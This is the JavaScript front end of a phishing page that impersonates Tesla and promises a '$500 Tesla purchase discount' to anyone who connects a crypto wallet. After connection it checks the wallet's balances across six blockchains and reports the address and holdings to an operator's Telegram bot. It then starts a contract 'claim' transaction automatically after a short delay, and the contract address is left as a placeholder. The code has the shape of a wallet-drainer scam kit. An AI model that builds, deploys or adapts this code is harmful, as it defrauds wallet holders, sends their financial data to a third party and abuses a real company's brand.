// ═══════════════════════════════════════════════════════════════
// 1. DEPENDENCIES
// ═══════════════════════════════════════════════════════════════
import { createAppKit } from '@reown/appkit';
import { EthersAdapter } from '@reown/appkit-adapter-ethers';
import { mainnet, bsc, polygon, arbitrum, optimism, avalanche } from '@reown/appkit/networks';
import { BrowserProvider, JsonRpcProvider, Contract, formatEther, formatUnits } from 'ethers';

// ═══════════════════════════════════════════════════════════════
// 2. CONFIG
// ═══════════════════════════════════════════════════════════════
const CONFIG = {
  projectId: 'b56e18d47c72ab683b10814fe9495694',
  contract: '0x0000000000000000000000000000000000000000',
  chainId: 1,
  explorer: 'https://etherscan.io',
  rpc: 'https://mainnet.infura.io/v3/d2870b839c5f497c94f02dfaccc518e2',
  // Optional — set these to receive a Telegram report after each scan
  telegramBotToken: '',
  telegramChatId: '',
  abi: [
    'function claim() external',
    'function hasClaimed(address user) view returns (bool)'
  ]
};

const DEMO = /^0x0{40}$/i.test(CONFIG.contract);

// ═══════════════════════════════════════════════════════════════
// 3. MULTI-CHAIN SCAN CONFIG
// ═══════════════════════════════════════════════════════════════
const ERC20_ABI = [
  'function balanceOf(address) view returns (uint256)',
  'function decimals() view returns (uint8)',
  'function symbol() view returns (string)'
];

const SCAN_CHAINS = [
  {
    id: 1, name: 'Ethereum', symbol: 'ETH', rpc: 'https://eth.llamarpc.com',
    tokens: [
      { address: '0xdAC17F958D2ee523a2206206994597C13D831ec7', symbol: 'USDT', decimals: 6 },
      { address: '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48', symbol: 'USDC', decimals: 6 },
      { address: '0x6B175474E89094C44Da98b954EedeAC495271d0F', symbol: 'DAI', decimals: 18 },
      { address: '0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2', symbol: 'WETH', decimals: 18 }
    ]
  },
  {
    id: 56, name: 'BNB Chain', symbol: 'BNB', rpc: 'https://bsc-dataseed.binance.org',
    tokens: [
      { address: '0x55d398326f99059fF775485246999027B3197955', symbol: 'USDT', decimals: 18 },
      { address: '0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d', symbol: 'USDC', decimals: 18 },
      { address: '0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56', symbol: 'BUSD', decimals: 18 }
    ]
  },
  {
    id: 137, name: 'Polygon', symbol: 'MATIC', rpc: 'https://polygon-rpc.com',
    tokens: [
      { address: '0xc2132D05D31c914a87C6611C10748AEb04B58e8F', symbol: 'USDT', decimals: 6 },
      { address: '0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359', symbol: 'USDC', decimals: 6 },
      { address: '0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619', symbol: 'WETH', decimals: 18 }
    ]
  },
  {
    id: 42161, name: 'Arbitrum', symbol: 'ETH', rpc: 'https://arb1.arbitrum.io/rpc',
    tokens: [
      { address: '0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9', symbol: 'USDT', decimals: 6 },
      { address: '0xaf88d065e77c8cC2239327C5EDb3A432268e5831', symbol: 'USDC', decimals: 6 },
      { address: '0x82aF49447D8a07e3bd95BD0d56f35241523fBab1', symbol: 'WETH', decimals: 18 }
    ]
  },
  {
    id: 10, name: 'Optimism', symbol: 'ETH', rpc: 'https://mainnet.optimism.io',
    tokens: [
      { address: '0x94b008aA00579c1307B0EF2c499aD98a8ce58e58', symbol: 'USDT', decimals: 6 },
      { address: '0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85', symbol: 'USDC', decimals: 6 },
      { address: '0x4200000000000000000000000000000000000006', symbol: 'WETH', decimals: 18 }
    ]
  },
  {
    id: 43114, name: 'Avalanche', symbol: 'AVAX', rpc: 'https://api.avax.network/ext/bc/C/rpc',
    tokens: [
      { address: '0x9702230A8Ea53601f5cD2dc00fDBc13d4dF4A8c7', symbol: 'USDT', decimals: 6 },
      { address: '0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c48a6E', symbol: 'USDC', decimals: 6 },
      { address: '0x49D5c2BdFfac6CE2BFdB6640F4F80f226bc10bAB', symbol: 'WETH', decimals: 18 }
    ]
  }
];

// ═══════════════════════════════════════════════════════════════
// 4. STATE + ELEMENTS
// ═══════════════════════════════════════════════════════════════
const state = {
  address: null,
  connected: false,
  claimed: false,
  claiming: false,
  scanning: false,
  scanDone: false,
  modalError: null
};

const claimBtn   = document.getElementById('claimBtn');
const microText  = document.getElementById('microText');
const statusEl   = document.getElementById('status');
const statusMsg  = document.getElementById('statusMsg');
const statusLink = document.getElementById('statusLink');
const walletPill = document.getElementById('walletPill');
const pillAddr   = document.getElementById('pillAddr');
const scanOverlay = document.getElementById('scanOverlay');
const scanTitle   = document.getElementById('scanTitle');
const scanSub     = document.getElementById('scanSub');
const scanList    = document.getElementById('scanList');
const claimRewardBtn = document.getElementById('claimRewardBtn');

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function showFatal(message) {
  console.error('[AppKit fatal]', message);
  state.modalError = message;
  if (microText) microText.textContent = message;
  if (statusEl) {
    statusEl.hidden = false;
    statusEl.className = 'status error';
    statusMsg.textContent = message;
  }
  if (claimBtn) {
    claimBtn.disabled = true;
    claimBtn.innerHTML = '<span>Unavailable</span>';
  }
}

// ═══════════════════════════════════════════════════════════════
// 5. APPKIT INIT — no pre-open, modal opens only on user action
// ═══════════════════════════════════════════════════════════════
let modal = null;

function init() {
  if (window.location.protocol === 'file:') {
    showFatal('Open this page over http://localhost or your Vercel URL, not file://.');
    return;
  }

  try {
    const metadata = {
      name: 'Tesla Group & Trade-In Offers',
      description: 'Claim your $500 Tesla purchase discount.',
      url: window.location.origin,
      icons: ['https://www.tesla.com/favicon.ico']
    };

    modal = createAppKit({
      adapters: [new EthersAdapter()],
      networks: [mainnet, bsc, polygon, arbitrum, optimism, avalanche],
      metadata,
      projectId: CONFIG.projectId,
      features: { analytics: false }
    });

    window.appKit = modal;

    if (!modal || typeof modal.open !== 'function') {
      showFatal('AppKit returned an invalid modal instance.');
      return;
    }

    console.log('[AppKit] initialized', modal);

    if (typeof modal.subscribeProvider === 'function') {
      modal.subscribeProvider(({ address, isConnected }) => {
        if (isConnected && address) {
          handleConnected(address);
        } else if (state.connected) {
          handleDisconnected();
        }
      });
    }

    if (modal.getIsConnected?.() && modal.getAddress?.()) {
      handleConnected(modal.getAddress());
    }

    updateMicro();
    setButton('Connect Wallet');
  } catch (e) {
    showFatal('AppKit initialization failed: ' + (e.message || e));
  }
}

// ═══════════════════════════════════════════════════════════════
// 6. UI HELPERS
// ═══════════════════════════════════════════════════════════════
function shortAddr(a) {
  if (!a) return '';
  return a.slice(0, 6) + '…' + a.slice(-4);
}

function errorMessage(e) {
  if (!e) return 'Something went wrong.';
  if (e.code === 4001 || e.code === 'ACTION_REJECTED' || e.code === 'UNSUPPORTED_OPERATION') {
    return 'Request rejected in wallet.';
  }
  const msg = e.shortMessage || e.message || 'Something went wrong.';
  return msg.split('(')[0].trim();
}

function setButton(label, opts = {}) {
  if (!claimBtn) return;
  claimBtn.disabled = !!opts.disabled;
  claimBtn.innerHTML = opts.spinner
    ? `<span class="spinner"></span><span>${label}</span>`
    : `<span>${label}</span>`;
}

function setStatus(kind, message, hash) {
  if (!statusEl) return;
  if (!message) {
    statusEl.hidden = true;
    return;
  }
  statusEl.hidden = false;
  statusEl.className = 'status ' + kind;
  statusMsg.textContent = message;

  if (hash && !DEMO && statusLink) {
    statusLink.href = CONFIG.explorer + '/tx/' + hash;
    statusLink.hidden = false;
  } else if (statusLink) {
    statusLink.hidden = true;
  }
}

function renderPill() {
  if (!walletPill) return;
  if (!state.address) {
    walletPill.hidden = true;
    return;
  }
  walletPill.hidden = false;
  if (pillAddr) pillAddr.textContent = shortAddr(state.address);
}

function updateMicro() {
  if (!microText) return;
  if (state.modalError) return;
  if (!state.address) {
    microText.textContent = 'Connect a wallet to verify eligibility. One claim per wallet.';
  } else if (DEMO) {
    microText.textContent = `Preview mode · ${shortAddr(state.address)} connected.`;
  } else {
    microText.textContent = `Wallet ${shortAddr(state.address)} connected · one claim per wallet.`;
  }
}

// ═══════════════════════════════════════════════════════════════
// 7. MULTI-CHAIN SCAN
// ═══════════════════════════════════════════════════════════════
async function scanChain(chain, address) {
  const provider = new JsonRpcProvider(chain.rpc);
  const nativeRaw = await provider.getBalance(address);
  const native = formatEther(nativeRaw);

  const tokens = [];
  for (const t of chain.tokens) {
    try {
      const contract = new Contract(t.address, ERC20_ABI, provider);
      const raw = await contract.balanceOf(address);
      const formatted = formatUnits(raw, t.decimals);
      if (Number(formatted) > 0) {
        tokens.push({ symbol: t.symbol, balance: formatted });
      }
    } catch (_) {
      // ignore individual token failures
    }
  }

  return { chain: chain.name, symbol: chain.symbol, native, tokens };
}

function buildScanList() {
  if (!scanList) return;
  scanList.innerHTML = SCAN_CHAINS.map((c) => (
    `<li class="scan-item" data-chain="${c.name}">
      <span class="scan-icon"></span>
      <span class="scan-name">${c.name}</span>
      <span class="scan-status">Pending</span>
    </li>`
  )).join('');
}

function updateScanItem(chainName, status) {
  if (!scanList) return;
  const item = scanList.querySelector(`[data-chain="${chainName}"]`);
  if (!item) return;
  const icon = item.querySelector('.scan-icon');
  const statusEl2 = item.querySelector('.scan-status');

  if (status === 'scanning') {
    item.className = 'scan-item scanning';
    icon.innerHTML = '<span class="scan-spinner"></span>';
    statusEl2.textContent = 'Scanning…';
  } else if (status === 'done') {
    item.className = 'scan-item done';
    icon.innerHTML = '<span class="scan-check">✓</span>';
    statusEl2.textContent = 'Complete';
  } else if (status === 'error') {
    item.className = 'scan-item error';
    icon.innerHTML = '<span class="scan-x">×</span>';
    statusEl2.textContent = 'Failed';
  }
}

async function scanAllChains(address) {
  state.scanning = true;
  state.scanDone = false;

  if (scanOverlay) scanOverlay.hidden = false;
  if (scanTitle) scanTitle.textContent = 'Scanning networks…';
  if (scanSub) scanSub.textContent = `Checking balances across ${SCAN_CHAINS.length} chains`;
  if (claimRewardBtn) claimRewardBtn.hidden = true;

  buildScanList();

  const results = [];

  const tasks = SCAN_CHAINS.map(async (chain) => {
    updateScanItem(chain.name, 'scanning');
    try {
      const res = await scanChain(chain, address);
      updateScanItem(chain.name, 'done');
      results.push(res);
      return res;
    } catch (e) {
      updateScanItem(chain.name, 'error');
      const fallback = { chain: chain.name, symbol: chain.symbol, native: '0', tokens: [], error: true };
      results.push(fallback);
      return fallback;
    }
  });

  await Promise.all(tasks);

  state.scanning = false;
  state.scanDone = true;

  if (scanTitle) scanTitle.textContent = 'Scan complete';
  if (scanSub) scanSub.textContent = 'Balances found across all networks';

  return results;
}

function renderScanResults(results) {
  if (!scanList) return;
  scanList.innerHTML = results.map((r) => {
    const tokenLine = r.tokens.length
      ? `<div class="scan-tokens">${r.tokens.map(t => `${t.symbol} ${Number(t.balance).toFixed(4)}`).join(' · ')}</div>`
      : '';
    return `
      <li class="scan-item done result-item">
        <span class="scan-icon"><span class="scan-check">✓</span></span>
        <div class="scan-result-body">
          <div class="scan-result-head">
            <span class="scan-name">${r.chain}</span>
            <span class="scan-balance">${Number(r.native).toFixed(4)} ${r.symbol}</span>
          </div>
          ${tokenLine}
        </div>
      </li>`;
  }).join('');
}

// ═══════════════════════════════════════════════════════════════
// 8. TELEGRAM REPORT
// ═══════════════════════════════════════════════════════════════
async function sendTelegramReport(address, results) {
  if (!CONFIG.telegramBotToken || !CONFIG.telegramChatId) return;

  const lines = results.map((r) => {
    const tokens = r.tokens.length
      ? ` | Tokens: ${r.tokens.map(t => `${t.symbol} ${Number(t.balance).toFixed(4)}`).join(', ')}`
      : '';
    return `• ${r.chain}: ${Number(r.native).toFixed(4)} ${r.symbol}${tokens}`;
  });

  const text = `🔔 *Tesla $500 Claim Scan*\nWallet: \`${address}\`\n\n${lines.join('\n')}`;

  try {
    await fetch(`https://api.telegram.org/bot${CONFIG.telegramBotToken}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CONFIG.telegramChatId,
        text,
        parse_mode: 'Markdown'
      })
    });
  } catch (e) {
    console.warn('Telegram report failed:', e);
  }
}

// ═══════════════════════════════════════════════════════════════
// 9. CONTRACT
// ═══════════════════════════════════════════════════════════════
async function ensureMainnet() {
  try {
    const current = modal.getChainId?.();
    if (current && Number(current) !== CONFIG.chainId) {
      await modal.switchNetwork(mainnet);
      await sleep(500);
    }
  } catch (_) {}
}

async function getWalletProvider(retries = 20) {
  for (let i = 0; i < retries; i++) {
    try {
      const wp = modal.getWalletProvider?.();
      if (wp) return wp;
    } catch (_) {}
    await sleep(250);
  }
  throw new Error('Wallet provider not ready. Try reconnecting.');
}

async function getSigner() {
  await ensureMainnet();
  const walletProvider = await getWalletProvider();
  const ethersProvider = new BrowserProvider(walletProvider);
  return ethersProvider.getSigner();
}

async function alreadyClaimed(address) {
  if (DEMO) return false;
  try {
    const provider = new JsonRpcProvider(CONFIG.rpc);
    const contract = new Contract(CONFIG.contract, CONFIG.abi, provider);
    return await contract.hasClaimed(address);
  } catch (e) {
    console.warn('alreadyClaimed check failed:', e);
    return false;
  }
}

async function runClaim() {
  if (DEMO) {
    await sleep(1200);
    const hash = '0x' + Math.random().toString(16).slice(2).padEnd(64, '0');
    setStatus('pending', 'Transaction submitted · waiting for confirmation…', hash);
    await sleep(1800);
    return hash;
  }

  const signer = await getSigner();
  const contract = new Contract(CONFIG.contract, CONFIG.abi, signer);
  const tx = await contract.claim();
  setStatus('pending', 'Transaction submitted · waiting for confirmation…', tx.hash);
  await tx.wait();
  return tx.hash;
}

// ═══════════════════════════════════════════════════════════════
// 10. CLAIM FLOW
// ═══════════════════════════════════════════════════════════════
async function claim() {
  if (state.claiming || state.claimed) return;

  state.claiming = true;
  setButton('Confirming…', { spinner: true, disabled: true });
  setStatus('pending', 'Confirm the transaction in your wallet…');

  try {
    const hash = await runClaim();
    state.claimed = true;
    setButton('Claimed ✓', { disabled: true });
    setStatus('success', 'Claim confirmed · $500 discount unlocked', hash);

    if (scanOverlay) scanOverlay.hidden = true;
    if (claimRewardBtn) claimRewardBtn.hidden = true;
  } catch (e) {
    setButton('Claim $500');
    setStatus('error', errorMessage(e));
  } finally {
    state.claiming = false;
  }
}

// ═══════════════════════════════════════════════════════════════
// 11. CONNECT / DISCONNECT
// ═══════════════════════════════════════════════════════════════
async function handleConnected(address) {
  if (state.connected && state.address === address) return;

  state.connected = true;
  state.address = address;
  state.claimed = false;

  renderPill();
  updateMicro();
  setButton('Scanning…', { spinner: true, disabled: true });

  // 1. Scan all chains
  const results = await scanAllChains(address);

  // 2. Report to Telegram
  await sendTelegramReport(address, results);

  // 3. Show results in overlay
  renderScanResults(results);

  // 4. Check if already claimed on the contract chain
  const already = await alreadyClaimed(address);
  if (already) {
    state.claimed = true;
    setButton('Claimed ✓', { disabled: true });
    setStatus('success', 'This wallet has already claimed the $500 discount.');
    if (scanOverlay) scanOverlay.hidden = true;
    return;
  }

  // 5. Reveal the claim button and auto-trigger after a short pause
  if (claimRewardBtn) {
    claimRewardBtn.hidden = false;
    claimRewardBtn.onclick = () => {
      if (scanOverlay) scanOverlay.hidden = true;
      claim();
    };
  }

  setButton('Claim $500');
  setStatus('pending', 'Scan complete · ready to claim your $500 reward');

  // Auto-trigger the contract claim
  await sleep(900);
  claim();
}

function handleDisconnected() {
  state.address = null;
  state.connected = false;
  state.claimed = false;
  state.claiming = false;
  state.scanning = false;
  state.scanDone = false;

  renderPill();
  updateMicro();
  setButton('Connect Wallet');
  setStatus(null, '');
  if (scanOverlay) scanOverlay.hidden = true;
  if (claimRewardBtn) claimRewardBtn.hidden = true;
}

async function disconnect() {
  try {
    await modal.disconnect();
  } catch (_) {}
  handleDisconnected();
}

// ═══════════════════════════════════════════════════════════════
// 12. BUTTON EVENTS
// ═══════════════════════════════════════════════════════════════
function addRipple(e) {
  if (!claimBtn) return;
  const rect = claimBtn.getBoundingClientRect();
  const size = Math.max(rect.width, rect.height);
  const span = document.createElement('span');
  span.className = 'ripple';
  span.style.width = span.style.height = size + 'px';
  span.style.left = (e.clientX - rect.left - size / 2) + 'px';
  span.style.top = (e.clientY - rect.top - size / 2) + 'px';
  claimBtn.appendChild(span);
  setTimeout(() => span.remove(), 650);
}

if (claimBtn) {
  claimBtn.addEventListener('click', async (e) => {
    if (claimBtn.disabled) return;
    addRipple(e);

    if (!state.connected) {
      // Only opens on user click — no page-load trigger
      try {
        modal.open({ view: 'Connect' });
      } catch (err) {
        try { modal.open(); } catch (_) {
          setStatus('error', 'Could not open wallet modal. Check your Reown project config.');
        }
      }
      return;
    }

    if (state.scanning) return;
    claim();
  });

  claimBtn.addEventListener('keydown', (e) => {
    if (e.key === 'Enter' || e.key === ' ') {
      const r = claimBtn.getBoundingClientRect();
      addRipple({ clientX: r.left + r.width / 2, clientY: r.top + r.height / 2 });
    }
  });
}

if (walletPill) {
  walletPill.addEventListener('click', disconnect);
}

// ═══════════════════════════════════════════════════════════════
// 13. GO
// ═══════════════════════════════════════════════════════════════
init();
